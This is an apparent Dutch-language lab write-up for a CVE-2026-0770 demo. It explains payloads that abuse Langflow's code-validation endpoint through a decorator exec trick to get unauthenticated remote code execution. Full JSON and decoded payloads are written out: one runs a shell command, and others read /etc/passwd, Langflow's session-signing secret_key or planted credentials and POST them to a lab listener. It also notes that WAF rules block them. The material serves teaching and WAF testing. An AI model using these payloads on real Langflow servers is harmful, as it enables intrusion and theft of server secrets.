# Uitleg van de payloads (code en flow)

Referentie bij de CVE-2026-0770-demo. Legt uit wat elke payload in `payloads/`
doet, hoe de code werkt en bij welke MITRE-fase hij hoort.

Opstelling: **victim** = Ubuntu (`172.16.120.128`), draait de Docker-stack.
**aanvaller** = Kali (`172.16.120.136`), draait de listener en stuurt de payloads
via BunkerWeb naar `http://172.16.120.128:8080/api/v1/validate/code`.

---

## Het mechanisme dat ze allemaal delen

Het endpoint `/api/v1/validate/code` verwacht JSON met één veld `code`: een stuk
Python dat Langflow "valideert". De validator **voert elke functiedefinitie uit**
om ze te controleren. Daar misbruiken we een **decorator** voor.

Een decorator (`@iets`) draait op het moment dat de functie wordt *gedefinieerd*,
niet wanneer ze wordt aangeroepen. Daarom staat elke payload in deze vorm:

```python
@exec("<onze code>")
def f(): pass
```

Zodra Langflow `f` aanmaakt om te valideren, draait `exec("<onze code>")`. `f()`
wordt nooit aangeroepen — dat hoeft niet, de code is al uitgevoerd bij het
definiëren. (Python probeert daarna `None(f)` → `TypeError: 'NoneType' object is
not callable`. Die fout is normaal; de code draaide ervóór al.)

In de JSON zijn `\"` ontsnapte aanhalingstekens en `\n` een regeleinde. De `exec`
gebruikt `urllib` (standaardbibliotheek) omdat de container geen `curl`/`wget` heeft.

> Het lek is de `exec()` van onze Python (= RCE). Een eventuele uitgaande POST is
> enkel het afleverkanaal, niet de kwetsbaarheid zelf.

---

## 1. `uitvoering.json` — Execution

**JSON**
```json
{"code":"@exec(\"import os;os.system('id > /tmp/bewijs.txt')\")\ndef f(): pass"}
```

**Uitgepakte code**
```python
@exec("import os;os.system('id > /tmp/bewijs.txt')")
def f(): pass
```

**Flow**
1. Langflow valideert `f` → `exec(...)` draait.
2. `os.system('id > /tmp/bewijs.txt')` voert het shell-commando `id` uit en
   schrijft de uitvoer naar `/tmp/bewijs.txt` **in de container**.

**Bewijs** (op de victim): `docker exec langflow-lab cat /tmp/bewijs.txt`
→ `uid=1000(user) gid=0(root) groups=0(root)`.

**Wat het aantoont:** willekeurige code-/commando-uitvoering op afstand, zonder
login. Het bewijs staat als bestand op de server, niet enkel in het HTTP-antwoord.
MITRE: **Initial Access + Execution**.

---

## 2. `exfiltratie-passwd.json` — Exfiltration (gekozen demo)

**JSON**
```json
{"code":"@exec(\"import urllib.request as u;d=open('/etc/passwd','rb').read();u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=d, method='POST'))\")\ndef f(): pass"}
```

**Uitgepakte code**
```python
import urllib.request as u
d = open('/etc/passwd','rb').read()
u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=d, method='POST'))
```

**Flow**
1. Leest `/etc/passwd` — een bestand dat **al op de server staat** (niet door ons
   geplant) — volledig in `d`.
2. POST't de inhoud naar de Kali-listener (`172.16.120.136:9000`).

**Bewijs** (op Kali): `cat exfil/ontvangen/*` toont de inhoud van `/etc/passwd`;
de listener print `ontvangen <N> bytes van 172.16.120.128`.

**Wat het aantoont:** met de RCE lees je bestanden die je niet toebehoren en
stuur je ze de server uit. Simpel, realistisch, nul setup. MITRE: **Exfiltration**.

---

## 3. `exfiltratie.json` — Exfiltration (merker, zwakker)

**JSON**
```json
{"code":"@exec(\"import urllib.request as u;open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001');u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=open('/tmp/dummy.txt','rb').read(), method='POST'))\")\ndef f(): pass"}
```

**Uitgepakte code**
```python
import urllib.request as u
open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001')          # maakt het bestand ZELF aan
u.urlopen(u.Request('http://172.16.120.136:9000/upload',
          data=open('/tmp/dummy.txt','rb').read(), method='POST'))
```

**Flow:** maakt eerst `/tmp/dummy.txt` met `NEP-TESTDATA-001`, leest dat terug en
stuurt het naar de listener.

**Beperking:** je stuurt data die je **zelf net plantte**, dus dit bewijst enkel
het transport-kanaal, niet dat er waardevolle data op de server stond. Daarom
gebruiken we liever `exfiltratie-passwd.json`. MITRE: **Exfiltration**.

---

## 4. `exfiltratie-serverdata.json` — Exfiltration (echt servergeheim, optioneel)

**JSON**
```json
{"code":"@exec(\"import urllib.request as u;d=open('/app/data/.cache/langflow/secret_key','rb').read();u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=d, method='POST'))\")\ndef f(): pass"}
```

**Flow:** leest `/app/data/.cache/langflow/secret_key` (de sleutel die Langflow
zelf aanmaakt en gebruikt om sessietokens te ondertekenen) en stuurt die naar de
listener.

**Checken dat het bestand bestaat** (op de victim):
`docker exec langflow-lab cat /app/data/.cache/langflow/secret_key`.

**Wat het aantoont:** exfiltratie van een echt, bestaand servergeheim i.p.v. een
merker. Sterker verhaal, maar niet nodig voor de basisdemo. MITRE: **Exfiltration**.

---

## 5. `exfiltratie-credentials.json` — Exfiltration (vereist seeding, optioneel)

**JSON**
```json
{"code":"@exec(\"import urllib.request as u;d=open('/app/secrets/credentials.txt','rb').read();u.urlopen(u.Request('http://172.16.120.136:9000/upload', data=d, method='POST'))\")\ndef f(): pass"}
```

**Flow:** leest `/app/secrets/credentials.txt` en stuurt het naar de listener.
Dat bestand moet je eerst **zelf** op de victim plaatsen (nep productie-secrets,
zie `seed/credentials.txt`):
```bash
docker exec langflow-lab mkdir -p /app/secrets
docker cp credentials.txt langflow-lab:/app/secrets/credentials.txt
```

**Beperking:** net als de merker plant je dit zelf, dus minder "echt" dan passwd
of secret_key. Dramatischer qua inhoud, maar extra setup. MITRE: **Exfiltration**.

---

## Overzicht

| Payload | Leest | Al op server? | Fase | Gebruik |
|---|---|---|---|---|
| `uitvoering.json` | — (schrijft `id` weg) | n.v.t. | Execution | **ja** |
| `exfiltratie-passwd.json` | `/etc/passwd` | ✅ | Exfiltration | **ja (gekozen)** |
| `exfiltratie.json` | zelfgemaakte merker | ❌ (zelf geplant) | Exfiltration | zwakker |
| `exfiltratie-serverdata.json` | `secret_key` | ✅ | Exfiltration | optioneel/bonus |
| `exfiltratie-credentials.json` | nep-credentials | ❌ (seeding nodig) | Exfiltration | optioneel |

**WAF-gedrag (eis 7):** met CRS **aan** worden deze payloads geblokkeerd (HTTP
403) omdat de CRS letterlijke woorden als `os`/`popen`/`urllib` in de body
herkent; met CRS **uit** gaan ze door (HTTP 200).
